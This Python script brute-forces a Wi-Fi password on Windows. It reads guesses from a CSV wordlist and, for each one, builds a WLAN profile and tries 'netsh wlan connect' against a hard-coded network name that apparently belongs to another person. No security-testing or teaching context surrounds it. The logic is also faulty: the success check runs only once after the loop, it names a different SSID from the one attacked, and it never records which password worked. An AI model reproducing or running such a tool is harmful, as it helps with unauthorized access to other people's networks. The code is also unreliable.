import csv
import os
import subprocess
import tempfile
from xml.sax.saxutils import escape


def connect_wifi_password(ssid: str, password: str) -> None:
  safe_ssid = escape(ssid)
  safe_password = escape(password)

  profile_xml = f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{safe_ssid}</name>
    <SSIDConfig>
        <SSID>
            <name>{safe_ssid}</name>
        </SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>auto</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>WPA2PSK</authentication>
                <encryption>AES</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{safe_password}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>"""

  with tempfile.NamedTemporaryFile("w", suffix=".xml", delete=False) as f:
    f.write(profile_xml)
    xml_path = f.name

  try:
    subprocess.run(
        ["netsh", "wlan", "add", "profile", f"filename={xml_path}"],
        check=True,
    )
    subprocess.run(
        ["netsh", "wlan", "connect", f"name={ssid}"],
        check=True,
    )
  finally:
    os.remove(xml_path)

def is_connected_to(ssid: str) -> bool:
    result = subprocess.run(
        ["netsh", "wlan", "show", "interfaces"],
        capture_output=True,
        text=True,
    )
    output = result.stdout

    return f'SSID                   : {ssid}' in output


if __name__ == "__main__":
    ssid = "Abhijit@12"
    csv_path = r"C:\Users\Shahnawaz\Downloads\pins.csv"

    with open(r"C:\Users\Shahnawaz\Downloads\pins.csv",
          "r", newline="", encoding="utf-8-sig") as file:
        reader = csv.reader(file)

        for row in reader:
            if not row:
                continue

            password = row[0].strip()

            if not password or password.lower() == "password":
                continue

            print(f"Trying password: {password}")
            connect_wifi_password(ssid, password)

    if is_connected_to("Abhijit12"):
        print("Successfully connected to Abhijit12")
    else:
        print("Not connected")
